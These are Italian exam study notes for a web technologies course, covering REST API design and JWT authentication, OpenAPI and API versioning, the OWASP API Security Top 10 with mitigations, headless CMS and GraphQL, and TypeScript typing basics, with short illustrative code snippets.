**Domanda tipica:** «Quale richiesta elenca le recensioni del venditore 5?» — `GET /sellers/5/reviews`; la gerarchia si esprime con URI nidificate, ma ogni risorsa resta referenziabile con una sola URI.

### Archetipi di risorse [COPERTURA]

Le risorse si raggruppano in quattro archetipi. Il **Document** è un concetto singolare, un'istanza o un record (es. `/leagues/serie-a/teams/napoli`) e si nomina al singolare. La **Collection** è una directory gestita dal server: il client può proporre aggiunte ma è la risorsa a decidere (es. `/leagues`) e si nomina al plurale. Lo **Store** è una directory gestita dal client, che crea, legge, aggiorna e cancella (es. `/users/1234/favourites`), anch'essa al plurale. Il **Controller** è un concetto procedurale, una funzione invocabile con parametri (es. `/alerts/1234/resend`, `/login`) e si nomina con verbi o frasi verbali.

### Query string: filtering e paginazione [COPERTURA]

I filtri si esprimono nella query string: `GET /users?role=admin`, oppure con parametri strutturati `?age.gt=18&age.lte=40`. La paginazione si fa con `?size=10&page=2`, che restituisce i risultati dall'11° al 20°. Quando i criteri diventano troppo complessi si usa un controller dedicato nella collection o nello store, per esempio `POST /users/search` con i criteri nel body.

### Implementazione [COPERTURA]

Un'API REST si implementa come una tradizionale applicazione web che ascolta richieste HTTP, con tre differenze: la risposta è machine-friendly (JSON) invece di HTML; l'input arriva in rappresentazione machine-friendly invece che da form; e non essendoci sessioni servono altri schemi di autenticazione.

### Sicurezza: token-based auth [ALTA PRIORITÀ]

Bisogna distinguere autenticazione (verificare che l'utente sia legittimo) da autorizzazione (permettere ad alcuni utenti solo alcune risorse). Il flusso token-based funziona così: 1) il client invia username e password; 2) l'API valida le credenziali e genera un token; 3) il token viene restituito al client; 4) il client lo rimanda nell'header `Authorization` in ogni richiesta autenticata; 5) l'API lo verifica prima di rispondere.

**Domanda tipica:** «Descrivere il flusso di autenticazione token-based.» — Le credenziali si mandano una sola volta; poi si usa il token nell'header `Authorization`, e il server lo verifica a ogni richiesta perché l'API è stateless.

### JWT [ALTA PRIORITÀ]

Il **JWT** è uno standard aperto (RFC 7519) per condividere claim in sicurezza. È una stringa `Header.Payload.Signature`, con tre parti separate da `.`. L'Header contiene il tipo di token e la funzione di hashing (es. `{"alg":"HS256","typ":"JWT"}`), codificato in Base64Url. Il Payload contiene i claim, personalizzabili o registrati (per esempio `exp` = scadenza), sempre in Base64Url. La Signature è un hash crittografico calcolato su header + payload + **secret key**, che possiede solo il server emittente.

Attenzione: Base64Url è **codifica, non cifratura**, quindi il contenuto è leggibile da chiunque; la sicurezza sta tutta nella firma.

**Domanda tipica:** «Che cosa garantisce la firma di un JWT?» — Garantisce integrità e autenticità: chiunque modifichi header o payload senza la secret key invalida la firma. Non garantisce segretezza, perché Base64Url è invertibile.

### Funzioni di hash crittografiche [COPERTURA]

Le funzioni di hash crittografico mappano un input binario arbitrario su un digest a dimensione fissa. Le loro proprietà sono: **praticamente senza collisioni**, facili da calcolare e impossibili da invertire. La firma di un JWT è più complessa di una hash semplice (es. HS256, RS256).

### Express: middleware e auth [COPERTURA]

Una pila Express tipica usa `morgan('dev')` per i log, `cors()` per consentire qualsiasi origine ed `express.json()` per parsare il payload JSON; l'error handler risponde con un JSON contenente status e descrizione, usando `err.status || 500`. Per i token si usa la libreria `jsonwebtoken`, con `Jwt.sign({user}, TOKEN_SECRET, {expiresIn})` e `Jwt.verify(token, secret, cb)`:

```js
static issueToken(username) {
  return Jwt.sign({ user: username }, process.env.TOKEN_SECRET,
    { expiresIn: `${24*60*60}s` });
}
static isTokenValid(token, callback) {
  Jwt.verify(token, process.env.TOKEN_SECRET, callback);
}
```

Il middleware di autenticazione legge l'header `authorization`, estrae il token e lo verifica: se è assente o non valido chiama `next({status:401})`; se è valido imposta `req.username` e chiama `next()`. L'autorizzazione per risorsa (per esempio consentire di modificare solo i propri to-do) richiede un middleware dedicato (`ensureUsersModifyOnlyOwnTodos`): senza permesso si risponde **403 Forbidden**, non 401.

### Regole di design REST [COPERTURA]

RESTRuler rileva una serie di regole di design: RC401 (401 per credenziali errate), PluralNoun (collezioni e store al plurale), SingularNoun (document al singolare), NoTrailingSlash, VerbController, NoCRUDNames, ContentType, DescriptionType, ForwardSlash, NoTunnel (GET/POST non tunnelano altri metodi), GETRetrieve (GET solo per recuperare rappresentazioni), Hyphens, Lowercase, NoUnderscores.

### OpenAPI (antipasto) [COPERTURA]

OpenAPI è uno standard formale e aperto per descrivere API HTTP (ex Swagger), con descrizioni in JSON/YAML. Le sue ragioni sono: standardizzazione, documentazione automatica, code generation e leggibilità sia umana che machine. Vedi Lezione 20.

```yaml
openapi: 3.1.0
info:
  title: A minimal specification
  version: 0.0.1
paths: {} # No endpoints defined
```

```js
/**
 * @swagger
 * /auth:
 *   post:
 *     description: Authenticate user
 */
authenticationRouter.post("/auth", async (req, res) => { /* ... */ });
```

## Lezione 20 — API REST: documentazione, evoluzione e hardening

### OpenAPI [ALTA PRIORITÀ]

**OpenAPI** è uno standard aperto e formale per descrivere API HTTP, ex *Swagger*, ed è lo standard più adottato industrialmente. Le ragioni della sua adozione sono: standardizzazione, documentazione automatica, code generation (sia client sia stub server) e leggibilità umana e machine, che permette il discovery dell'API. La specifica minima è un documento JSON/YAML che rappresenta un oggetto JSON con tre campi alla radice: `openapi` (la versione della specifica), `info` (i metadati: title, version) e `paths` (gli endpoint).

```yaml
openapi: 3.1.0
info:
  title: A minimal specification
  version: 0.0.1
paths: {} # nessun endpoint definito
```

**Domanda tipica:** «Quali sono i tre campi alla radice di una specifica OpenAPI?» — `openapi` (versione della specifica), `info` (titolo e versione dell'API) e `paths` (gli endpoint, con metodi, parametri, request body e risposte). Esempio minimo: `openapi: 3.1.0 / info: {title, version} / paths: {}`.

### Paths [ALTA PRIORITÀ]

Ogni endpoint è un **path**: per ogni endpoint si dichiarano i metodi HTTP supportati e, per ogni metodo, i parametri di input (path parameter, header, …), l'eventuale request body e le risposte possibili. Per esempio `/auth` accetta POST con body `{usr, pwd}` e risponde `200` se le credenziali sono ok, `401` se non lo sono:

```yaml
/auth:
  post:
    requestBody:
      content:
        application/json:
          schema: { type: object, properties: { usr: {type: string}, pwd: {type: string} } }
    responses:
      "200": { description: User authenticated }
      "401": { description: Invalid credentials }
```

**Domanda tipica:** «Che cosa descrive un path nella specifica?» — I metodi supportati, i parametri attesi, il request body e le risposte di un endpoint; è la base per documentazione e code generation.

### Strumenti e code generation [COPERTURA]

Gli strumenti sono **Swagger Editor** (scrive la specifica e mostra l'anteprima), **Swagger Codegen** (genera codice dalla specifica) e **Swagger UI** (documentazione interattiva); come alternativa gratuita esiste `openapi-generator.tech`. Per il server genera solo stub (ASP.NET, Go, Java, JaxRS, Micronaut, Kotlin, Node.js, Flask, Scala, Spring); per il client genera SDK in C#, Dart, Go, Java, JavaScript, Kotlin, PHP, Python, R, Ruby, Scala, Swift, TypeScript.

### OpenAPI-driven development [COPERTURA]

Se la specifica è definita **prima** del codice si ha la massima code generation, l'indipendenza tra team (front-end, back-end, QA) e l'allineamento degli stakeholder.

### Contratto API [COPERTURA]

Un'API è un **impegno** verso i clienti sull'esposizione di un'interfaccia, anche non scritto. Il contratto include: percorsi URL e metodi, formato dei request/response body, status code, requisiti di autenticazione/autorizzazione, formato degli errori e aspettative di performance.

### Evoluzione: cause [COPERTURA]

Le API evolvono perché cambiano le regole di business, i requisiti del frontend, le app mobile (nuovi campi), il modello dati si rivela insufficiente, emergono problemi di performance, requisiti di sicurezza o integrazioni con terze parti.

### Cambiamenti sicuri vs breaking [ALTA PRIORITÀ]

Un cambiamento è **sicuro** se non influisce sui clienti esistenti, **breaking** se può farli smettere di funzionare. Sono sicuri: aggiungere endpoint, aggiungere un campo opzionale in request/response, aggiungere un filtro con default, rifattorizzare l'interno senza cambiare il comportamento. Sono breaking: rinominare o rimuovere un campo, cambiarne il tipo, cambiare uno status code, cambiare il formato degli errori, cambiare la semantica di un endpoint, cambiare i requisiti di autenticazione. Per esempio sostituire `completed: boolean` con `status: TODO|IN-PROGRESS|DONE` è breaking; aggiungere un campo è sicuro perché i client ignorano i campi sconosciuti.

**Domanda tipica:** «Quale cambiamento è breaking: aggiungere un campo opzionale o rinominare un campo?» — Rinominare un campo (o cambiarne tipo, status code o semantica) è breaking; aggiungere un campo opzionale è sicuro perché i client tollerano i campi sconosciuti.

### Versionamento [COPERTURA]

Quando la retro-compatibilità si rompe, la soluzione è mantenere online entrambe le versioni e lasciare che i client usino versioni diverse. Con l'**URI versioning** (`/api/v1/tasks`, `/api/v2/tasks`) è facile capire, testare, documentare e instradare le versioni, ma si duplicano controller e router; in alternativa si usa un header (`X-API-Version: 2`) o `Accept: application/vnd.academy.tasks.v2+json`. Le regole sono: non creare una nuova versione per piccoli cambiamenti (solo per i breaking); tenere più versioni contemporanee è un grosso sforzo; in pratica si aggiunge senza versionare e si rimuove o ridefinisce con il versionamento.

### Deprecation e sunset [ALTA PRIORITÀ]

Il ciclo di vita di un'API è: **Active** (raccomandata) → **Deprecated** (funziona ancora, ma conviene migrare) → **Sunset** (annunciata la data di rimozione) → **Removed**. Non si devono rompere i client in silenzio: serve un preavviso equo e degli header di avvertimento: `Deprecation: true`, `Sunset: Wed, 31 Dec 2026 23:59:59 GMT`, `Link: </docs/migrate-v1-to-v2>; rel="deprecation"`. In Spring Boot gli header si mettono sulla `ResponseEntity`; in Django Ninja si assegnano sulla risposta.

```http
HTTP/1.1 200 OK
Deprecation: true
Sunset: Wed, 31 Dec 2026 23:59:59 GMT
Link: </docs/migrate-v1-to-v2>; rel="deprecation"
```

**Domanda tipica:** «Quali header comunicano il deprecamento?» — `Deprecation`, `Sunset` (con la data di rimozione) e `Link` con `rel="deprecation"` verso la documentazione di migrazione.

### OWASP API Security Top 10 [COPERTURA]

La lista OWASP API Security Top 10 è: 1 BOLA, 2 Broken Authentication, 3 Broken Object Property Level Authorization, 4 Unrestricted Resource Consumption, 5 Broken Function Level Authorization, 6 Unrestricted Access to Sensitive Business Flows, 7 SSRF, 8 Security Misconfiguration, 9 Improper Inventory Management, 10 Unsafe Consumption of APIs.

### BOLA [ALTA PRIORITÀ]

Nel BOLA un client autenticato richiede un oggetto che non gli appartiene (per esempio `GET /api/tasks/42` di un altro utente), perché si confia troppo sulla sola autenticazione. L'autenticazione dice **chi** è il client, non **che cosa** può fare: ogni accesso a un oggetto deve verificare la **proprietà**, per esempio con un filtro per `owner` nella query.

**Domanda tipica:** «Che cos'è BOLA e come si mitiga?» — È Broken Object Level Authorization: accessi a oggetti di altri utenti con una sessione valida. La mitigazione è il controllo di proprietà su ogni oggetto (filtro per proprietario); non si deve mai affidarsi solo all'autenticazione.

### Broken Authentication [COPERTURA]

L'impatto è il controllo di account altrui. Si è vulnerabili se: la chiave segreta del JWT è esposta o prevedibile, le password sono deboli, le operazioni sensibili non richiedono conferma della password, i token non vengono validati (per esempio si ignora la scadenza) o non c'è lockout contro il brute force.

### Broken Object Property Level Authorization [COPERTURA]

Consiste nell'accesso non autorizzato a proprietà private o sensibili, con divulgazione di dati. Si è vulnerabili se si espongono proprietà sensibili o se se ne permette modifica, aggiunta o eliminazione; il difetto tipico è restituire i modelli direttamente, senza DTO o schema.

### Unrestricted Resource Consumption [COPERTURA]

Senza limiti a interazioni e consumi si rischia DoS o costi eccessivi. I limiti da impostare sono: execution timeout, rate limit, memoria massima, numero di processi, dimensione dei file upload, record per pagina e limiti di spesa verso terze parti.

### Rate limiting [COPERTURA]

Il rate limiting è il **meccanismo** che limita le richieste per utente o per funzionalità per unità di tempo. È utile contro abusi, brute-force, costi, per il fair usage, per gli endpoint costosi e per i sovraccarichi. In Express si usa `express-rate-limit` (`windowMs`, `limit`); in Django Ninja il throttling globale, di router o di metodo (`AnonRateThrottle("1/s")`); in Spring Bucket4j. Limite superato si risponde **429 Too Many Requests**.

```js
const limiter = rateLimit({
  windowMs: 60 * 1000,
  limit: 10, // max richieste per finestra temporale
})
app.use(limiter)
```

### Broken Function Level Authorization [COPERTURA]

Consiste nell'accesso a funzionalità non autorizzate: per esempio l'operazione staff `DELETE /api/tags/{id}` con un controllo errato o assente.

### Unrestricted Access to Sensitive Business Flows [COPERTURA]

I flussi sensibili sono: acquisto (scalping delle scorte), commenti/post (spam), prenotazione (slot occupati). La mitigazione è identificare i flussi e usare device fingerprinting, human-detection, pattern d'uso non umani e blocco IP.

### SSRF [COPERTURA]

Un endpoint che chiede URI remoti forniti dal client, se non valida l'URI, permette all'attaccante di forzare richieste verso destinazioni inattese, con esposizione di dati sensibili.

### Security Misconfiguration [COPERTURA]

Configurazioni complesse trascurate: debug/dev in produzione con stack trace, TLS non configurato, patch mancanti.

### Error responses [COPERTURA]

Gli errori fanno parte del contratto: devono essere prevedibili e consistenti, per esempio `{error: "VALIDATION_ERROR", message, details:{field}}`. Non si devono far trapelare internals (come `NullPointerException at TaskService.java:47`).

```json
{
  "error": "VALIDATION_ERROR",
  "message": "Title must not be blank",
  "details": { "field": "title" }
}
```

### Improper Inventory Management [COPERTURA]

Consiste nel non sapere quali endpoint, versioni e ambienti sono esposti; API vecchie dimenticate ma raggiungibili portano a auth debole, authz mancante e vulnerabilità note.

### Unsafe Consumption of APIs [COPERTURA]

Consiste nel fidarsi dei dati di terze parti più che dei client: servizi esterni fuori controllo possono essere compromessi, reindirizzare o inviare payload malevoli (per esempio SQL injection).

### Osservabilità [COPERTURA]

Le domande da farsi sono: l'app è in esecuzione? Il DB è raggiungibile? Ci sono richieste fallite? Endpoint lenti? Molte risposte 401/403/404/500? Rate limit superati? Vecchie versioni in uso? Senza osservabilità i problemi di produzione sono congetture. Con **Spring Boot Actuator** si espone tutto con `management.endpoints.web.exposure.include=*`; `GET /actuator/health` risponde `UP`, `DOWN`, `OUT_OF_SERVICE` o `UNKNOWN`, e si hanno `/actuator/metrics` ed `/actuator/metrics/{name}`. In **Django Ninja** si fa un health check senza auth con una query semplice (`SELECT 1`):

```python
@api.get("/health", auth=None)
def health(request):
    with connection.cursor() as cursor:
        cursor.execute("SELECT 1")
    return {"status": "ok", "database": "ok"}
```

Sul logging: sì a fallimenti di auth/authz, violazioni del rate limit, errori server imprevisti, uso di API deprecate, azioni amministrative, modifiche ai dati e guasti dei servizi esterni; no a password, token, header `Authorization` completo, dati personali sensibili e corpi delle richieste completi di default. I log possono diventare essi stessi un rischio per la sicurezza.

## Lezione 21 — CMS (headless) e GraphQL

### Sfide dei contenuti [COPERTURA]

L'obiettivo chiave di molte web app è mostrare contenuti agli utenti, ma i contenuti cambiano molto frequentemente e crescono esponenzialmente (circa 7 milioni di pagine su Wikipedia). Codificare intere pagine a mano richiede competenze tecniche e rallenta il flusso di lavoro; chi si occupa dei contenuti in genere non è uno sviluppatore web; gestire versioni diverse dei contenuti pubblicati non è banale; e imporre un flusso di lavoro strutturato è difficile.

### CMS [ALTA PRIORITÀ]

Un **CMS** (Content Management System) è una web application progettata per permettere la modifica collaborativa, l'organizzazione e la pubblicazione di contenuti **senza scrivere una sola riga di codice**, tramite l'interfaccia utente fornita dal CMS stesso. Gli utenti non tecnici gestiscono e aggiornano i contenuti senza dipendere costantemente dagli sviluppatori web; è usato per blog, siti di news e siti e-commerce. Le funzionalità tipiche sono: web publishing, formattazione con editor WYSIWYG, version control, indicizzazione/ricerca/retrieval, autenticazione con permessi per gruppi, media manager ed estensibilità con temi e plugin.

**Domanda tipica:** «Che cos'è un CMS e a chi serve?» — È una web app per gestire e pubblicare contenuti senza codice tramite la sua UI; serve agli utenti non tecnici per aggiornare i contenuti senza dipendere dagli sviluppatori.

### Architetture: CMA/CDA e monolite [ALTA PRIORITÀ]

Un CMS tradizionale è fatto di **CMA** (Content Management Application: gli utenti non tecnici gestiscono i contenuti) e **CDA** (Content Delivery Application: rende i contenuti disponibili agli utenti finali). Nell'architettura **monolitica** CMA e CDA sono strettamente integrate: è facile da distribuire e gestire, ma poco flessibile e con canali limitati, perché la priorità è l'output web — e se servisse una REST API?

```mermaid
flowchart LR
  e[Editor di contenuti] --> cma[CMA]
  cma --> cda[CDA]
  cda --> u[Utenti finali]
```

**Domanda tipica:** «Che cosa sono CMA e CDA?» — La CMA gestisce i contenuti lato editor, la CDA li delivery agli utenti finali; nei CMS tradizionali sono integrate in un monolite.

### Headless CMS [ALTA PRIORITÀ]

Un **Headless CMS** è un CMS senza «testa»: separa la CMA (il corpo, l'organizzazione dei contenuti) dalla CDA (la testa, la presentazione). Non gestisce la presentazione, espone solo un'API, così i contenuti sono distribuibili su qualsiasi canale. Un **Decoupled CMS** è invece un CMS tradizionale con CMA e CDA disaccoppiate: si può usare la CDA inclusa oppure distribuire in altro modo via le API della CMA; la maggior parte dei CMS tradizionali è oggi decoupled (per esempio WordPress).

**Domanda tipica:** «Differenza tra headless e decoupled?» — L'headless elimina del tutto la CDA (resta solo l'API); il decoupled la mantiene ma la disaccoppia dalla CMA, rendendo la distribuzione sostituibile.

### Sicurezza e diffusi [COPERTURA]

Lo stesso CMS installato su molti siti significa che una vulnerabilità colpisce molti siti: bisogna aggiornare sempre (per esempio la SQL injection di WordPress 3.7.3–5.8.3, Joomla! 3.0.0–3.10.6 e 4.0.0–4.1.0). I CMS più diffusi sono **WordPress** (circa il 43% di tutti i siti web), Joomla, WooCommerce (e-commerce) e MediaWiki (Wikipedia, Fandom, WikiHow). L'installazione richiede i dati di connessione a un DB relazionale, la creazione delle tabelle e le credenziali admin; poi si aggiungono contenuti, utenti e template. Tra gli headless diffusi: Strapi (Node.js), Wagtail (Django), Ghost (Node.js), CrafterCMS (Java).

### Strapi [COPERTURA]

Per creare un progetto Strapi si usa `npx create-strapi-app@latest project-name`, poi `cd` e `npm run develop`: il pannello admin è su `/admin` e il server sulla root. Le risorse (content type, campi, relazioni, contenuti) si definiscono via GUI. La REST API è auto-generata: `GET/POST /api/:pluralApiId` e `GET/PUT/DELETE /api/:pluralApiId/:resourceId`. I token si creano in Settings > API Tokens (nome, durata, permessi di lettura/scrittura per risorsa) e si mandano nell'header `Authorization: Bearer <token>`, salvo endpoint pubblico.

```bash
npx create-strapi-app@latest project-name
cd project-name
npm run develop
```

```text
GET http://localhost:1337/api/professors
Authorization: Bearer <token>
```

Le query supportano `populate` (risorse collegate), `fields` (campi e ordine), `filters`, `sort` e `pagination`. I filtri si scrivono come `filters[field][operator]=value`, con operatori come `[$eq]`, `[$gte]`, `[$contains]`, `[$containsi]` (case-insensitive).

### GraphQL [ALTA PRIORITÀ]

REST ha dei limiti noti: **over-fetching** (si scaricano campi che non si usano), **under-fetching** (le risorse collegate richiedono richieste aggiuntive: utente → post → commenti…) e il problema dell'evoluzione/versionamento, con performance e trasferimenti deteriorati. **GraphQL** è un linguaggio di query per API, nato da Facebook (open source nel 2015, `spec.graphql.org`): invece di endpoint predefiniti, il client dichiara **dichiarativamente** in una query di quali dati ha bisogno, e il server risponde con esattamente quei dati. Una query può chiedere campi di risorse collegate (cognome dei professori + titoli dei corsi) senza richieste extra, e i filtri sono analoghi a SQL (`credits >= 6 AND (title CONTAINS «Web» OR ...)` con `gte`, `or`, `containsi`). In Strapi il plugin GraphQL aggiunge un Playground su `/graph`.

```mermaid
flowchart LR
  c[Client] -- query --> g[GraphQL server]
  g -- dati --> d[(Database)]
  g -- risposta --> c
```

```text
query {
  professors {
    data { attributes { lastName } }
  }
}
```

```text
query {
  courses(filters: {
    credits: { gte: 6 },
    or: [{title: {containsi: "Web"}},
         {title: {containsi: "TypeScript"}}]
  }) { data { attributes { title, credits } } }
}
```

**Domanda tipica:** «Che problemi risolve GraphQL rispetto a REST?» — Over-fetching e under-fetching: il client dichiara i campi esatti in una sola query, anche di risorse collegate, eliminando richieste molteplici e dati superflui.

### Generazione statica di siti [ALTA PRIORITÀ]

A volte il CMS è inefficiente: quando i dati cambiano poco (per esempio il menu di un ristorante, aggiornato ogni mese), ogni caricamento della pagina paga una query al DB per lo stesso contenuto; il caching aiuta, ma resta overhead di calcolo e di aggiornamento del CMS. L'**automatic static website generation** risolve così: le pagine sono renderizzate una sola volta al cambiamento dei dati e agli utenti sono servite pagine statiche, molto più efficienti del rendering dinamico. I generatori sono Hugo (Go), Gatsby (React), Jekyll (Ruby), Pelican (Python), Zola (Rust). Il flusso è: contenuti + templates → generatore → sito statico → web server → browser.

```mermaid
flowchart LR
  c[(Contenuti)] --> g[Generatore statico]
  t[Templates] --> g
  g --> s[Sito statico] --> w[Web server] --> b[Browsers]
```

**Domanda tipica:** «Quando conviene un generatore di siti statici?» — Quando i dati cambiano raramente: si renderizza una volta sola e si servono pagine statiche, evitando query e overhead per ogni richiesta.

## Lezione 22 — Esercitazione 1° Intercorso

### Contenuto [COPERTURA]

Stub: la lezione contiene solo «Esercizi FacSimile» — nessun concetto d'esame da questa lezione.

## Lezione 23 — TypeScript

### JavaScript e i tipi [COPERTURA]

JavaScript è **dinamicamente tipizzato**: una variabile può assumere tipi diversi nel tempo, e **debolmente tipizzato**: i cast impliciti vengono fatti in silenzio dal motore. Per esempio:

```js
let x;
console.log(typeof(x)); // undefined
x = 1.25e7;
console.log(typeof(x)); // number
x = "Hello Web Technologies!";
console.log(typeof(x)); // string
```

```js
let y = "100" - 1 + "42";
// string - number → number, number + string → string
console.log(`${y}: ${typeof(y)}`); // 9942: string
```

Questo è pratico per piccole attività web, ma con la complessità crescono bug subdoli e la DX peggiora (l'IDE aiuta poco) e il codice diventa poco manutenibile. Gli errori emergono solo a runtime: si invoca una non-funzione, si legge la proprietà sbagliata (`employee.nome`), si chiama un metodo inesistente (`team.add`).

### Transpiler e TypeScript [ALTA PRIORITÀ]

Poiché JS è già onnipresente, non si è creato un linguaggio da zero ma linguaggi che **compilano verso JS standard**: CoffeeScript, TypeScript, Dart, Elm. **TypeScript** è nato nel 2012 presso Microsoft (core developer Anders Hejlsberg): è un **superset di JavaScript** con typing statico, che compila a JS, ed è il flavor di JS più popolare.

```mermaid
flowchart LR
  s["Codice sorgente (nuovo linguaggio)"] --> t[Transpiler]
  t --> js["JavaScript standard"]
```

**Domanda tipica:** «TypeScript è un nuovo linguaggio?» — No: è un superset di JavaScript; ogni codice JS valido è TS valido, e `tsc` transpila in JS standard eseguibile ovunque giri JS.

### Installazione, compilazione, downleveling [COPERTURA]

Con `npm install -g typescript` si ottiene `tsc` globale (o si usa `npx` dai `node_modules`); i file sono `.ts`. Il compilatore rileva bug anche in JS puro (per esempio TS2554 per argomenti mancanti) e transpila `.ts` → `.js`. Il **downleveling** riscrive JS recente in JS vecchio (il target di default è ES3: le template string diventano `.concat()`); con `tsc --target es6` si ottiene ES6. Il vantaggio è usare feature moderne su browser vecchi.

### Dichiarare i tipi [COPERTURA]

I primitivi sono `string`, `number`, `boolean`; un'assegnazione errata produce TS2322. Gli array si scrivono `type[]` (e un `push` di un elemento sbagliato è un errore TS). Le funzioni tipizzano input e output (`greet(name: string): string`; tipo sbagliato → TS2345):

```ts
let courseName: string = "Web Technologies";
let credits: number = 6;
let isGreat: boolean = true;
```

```ts
let langs: string[] = ["TypeScript", "JavaScript", "PHP"];
langs.push({name: "C#"}); // errore in TS, ok in plain JS
```

```ts
function greet(name: string): string {
  return `Hello ${name.toUpperCase()}`;
}
```

Senza annotazione, TS **ininferisce** dal contesto (`[1,2,3]` → `number[]`); inferire `any` nel moderno dà errore (salvo `--strict false`). L'**implicit any** delle vecchie versioni (senza tipo e senza inferenza si assumeva `any`) diventa errore TS7006 con `noImplicitAny`.

### Object type, proprietà opzionali [COPERTURA]

Con l'**object type** si elencano proprietà e tipi (`{name: string, credits: number}`): una proprietà mancante dà TS2453, una proprietà sconosciuta in un literal dà TS2353. Una proprietà **opzionale** si marca con `?`: l'oggetto può ometterla, ma il valore sarà `undefined` e va gestito.

```ts
function printCourse(course: {name: string, credits: number}) {
  console.log(`Course name: ${course.name}`);
}
```

### Tipo `any` [ALTA PRIORITÀ]

**`any`** è un tipo speciale: con un valore `any` si può fare qualsiasi cosa senza lamentela del compilatore, perché si rinuncia a ogni verifica (gli errori restano possibili a runtime, per esempio `x.foo()` su un valore senza metodo). Il `typeof` di un `any` restituisce comunque il tipo reale a runtime.

**Domanda tipica:** «Che cosa succede con un valore di tipo any?» — Il compilatore non verifica nulla: tutte le operazioni sono ammesse e gli errori sono rinviati a runtime; `any` disattiva il checking su quel valore.

### Union types e narrowing [ALTA PRIORITÀ]

Un **union type** combina tipi con `|` (`number | string`); un'operazione è valida solo se lo è per ogni tipo dell'unione (per questo `toUpperCase` su `number|string` dà TS2339). Serve il **narrowing**: con `typeof code === "string"` o `Array.isArray(x)` TS restringe il tipo per branch.

```ts
function printError(code: number | string) {
  console.log(`Error code: ${code}`);
}
printError(404);
printError("401 Unauthorized");
```

```ts
function printError(code: number | string) {
  if (typeof code === "string") {
    // in questo branch code è string
  } else {
    // in questo branch code è number
  }
}
```

**Domanda tipica:** «Perché usare toUpperCase su una union number|string non compila?» — L'operazione deve valere per ogni membro dell'unione e `number` non ha `toUpperCase`; serve il narrowing con `typeof` per restringere al branch `string`.

### Type alias e interfacce [ALTA PRIORITÀ]

Il **type alias** dà un nome a un tipo con `type` (principio DRY): `type Credits = number | string`. L'**interface** è l'altro modo di nominare un object type (`interface Course { name: string; credits: number }`).

```ts
type Credits = number | string;
type Course = {
  name: string,
  credits: Credits
}
```

```ts
interface Course {
  name: string;
  credits: number;
}
```

La distinzione chiave: i **type non si riaprono** (una ridefinizione dà TS2300 duplicate identifier), le **interfacce si estendono sempre** (dichiarazioni omonime si fondono, declaration merging).

**Domanda tipica:** «Type alias e interface: differenza?» — Entrambi nominano tipi; solo le interface sono riapribili/estendibili (declaration merging), mentre i type ridefiniti danno TS2300.

### Typing strutturale [ALTA PRIORITÀ]

TS è **strutturalmente tipizzato**: la compatibilità dipende solo dalla struttura e dalle capacità dei tipi, non dai nomi (Java è nominativo). Così un `Pet` con le stesse proprietà di un `Person` è passabile dove serve un `Person`.

**Domanda tipica:** «TS è nominalmente o strutturale?» — Strutturale: conta la forma, non il nome; oggetti con le stesse proprietà sono assegnabili anche se i tipi hanno nomi diversi.

### Estensioni e combinazioni [COPERTURA]

Con `extends` tra interfacce il derivato richiede anche le proprietà base (`Bird extends Pet` richiede `name` + `flies`). Gli **intersection types** combinano tipi con `&`: il risultato ha le proprietà di ciascuno.

```ts
type Bird = Pet & { flies: boolean }
```

### Type assertions, literal types, enum [COPERTURA]

La **type assertion** `as` si usa quando lo sviluppatore sa più di TS (per esempio `getElementById("name") as HTMLInputElement`); non è enforce a runtime, solo a compile-time. I **literal types** sono tipi che sono valori specifici (`let alignment: "center"`) e sono utili nelle union: `type Alignment = "center"|"left"|"right"` (un valore fuori dà TS2820). L'**enum** è un insieme di costanti nominate, con valori numerati da 0 (`Priority.Medium` = 1).

```ts
const nameInput =
  document.getElementById("name") as HTMLInputElement;
```

```ts
type Alignment = "center" | "left" | "right";
alignment = "left";  // ok
alignment = "centre"; // errore TS2820
```

```ts
enum Priority {
  Low,
  Medium,
  High
}
```

### Function types [ALTA PRIORITÀ]

Le funzioni si tipizzano con **function type expression**: `type stringDecoratorFunction = (x: string, mode: boolean) => string`, oppure semplicemente `() => string`.

```ts
type stringDecoratorFunction =
  (x: string, mode: boolean) => string;
```

**Domanda tipica:** «Una funzione riassegnata con firma incompatibile compila?» — No: TS verifica la compatibilità delle firme; assegnare una funzione la cui firma non è compatibile con il tipo dichiarato produce un errore di compilazione.

### Generics [COPERTURA]

La motivazione è il software riutilizzabile su dati attuali e futuri: una identity function con `any` perde il tipo al ritorno, e con un tipo fisso funziona solo per quello. Le **type variables** sono tipi che lavorano su tipi, tra `<` e `>` dopo il nome: `identity<Type>(x: Type): Type`; il tipo si passa esplicitamente (`identity<string>("Hello")`) o si lascia inferire, e l'informazione sul tipo è preservata (a differenza di `any`). Si possono avere più type variables (`merge<T1, T2>`), array type-parametrici (`getFirst<T>(arr: T[]): T`) e classi generiche (`CustomCollection<T>`).

```ts
function identity<Type>(x: Type): Type {
  return x;
}
let s = identity<string>("Hello"); // Type impostato esplicitamente
let n = identity(42);              // inferenza automatica
```

```ts
function merge<T1, T2>(x: T1, y: T2)
  : {field: T2, otherField: T1} {
  return {field: y, otherField: x};
}
```

```ts
class CustomCollection<T> {
  list: T[] = [];
  addElement(element: T): number {
    return this.list.push(element);
  }
}
let c = new CustomCollection<string>();
```

I **vincoli** si scrivono `T extends Animal`: limitano la variabile ai sottotipi di Animal e permettono l'accesso alle loro proprietà (per esempio `species`).

### void, unknown, never [ALTA PRIORITÀ]

**`void`** è il ritorno delle funzioni senza valore (senza `return` o con `return` vuoto). **`unknown`** accetta qualunque valore ma è come `any` solo in apparenza: è più sicuro perché nessuna operazione è ammessa (TS18046) finché il tipo non è ristretto o castato. **`never`** indica valori mai osservati: il ramo irraggiungibile dopo aver discriminato tutti i casi di una union, o il ritorno di funzioni che lanciano sempre.

**Domanda tipica:** «Differenza tra any e unknown?» — Both ammettono qualsiasi assegnazione, ma con `unknown` il compilatore vieta le operazioni finché il tipo non è ristretto o castato; `any` le permette tutte.

### Strictness [COPERTURA]

Il comportamento è di default opt-in (tipi opzionali, `any` quando non inferibile). **`noImplicitAny`** rende errore ogni implicit any. **`strictNullChecks`**: di default `null`/`undefined` sono assegnabili a qualunque tipo (la *billion dollar mistake*); il flag impone la gestione esplicita (per esempio il risultato di `find` può essere `undefined`). Nelle versioni moderne lo strict mode è di default.

## Lezione 24 — Orientamento

### Contenuto [COPERTURA]

Stub: «Orientamento magistrale e percorso lavorativo» — nessun concetto d'esame da questa lezione.

# Lezioni 25–29 — Appunti narrativi per l'esame scritto

## Lezione 25 — Frontend Tooling

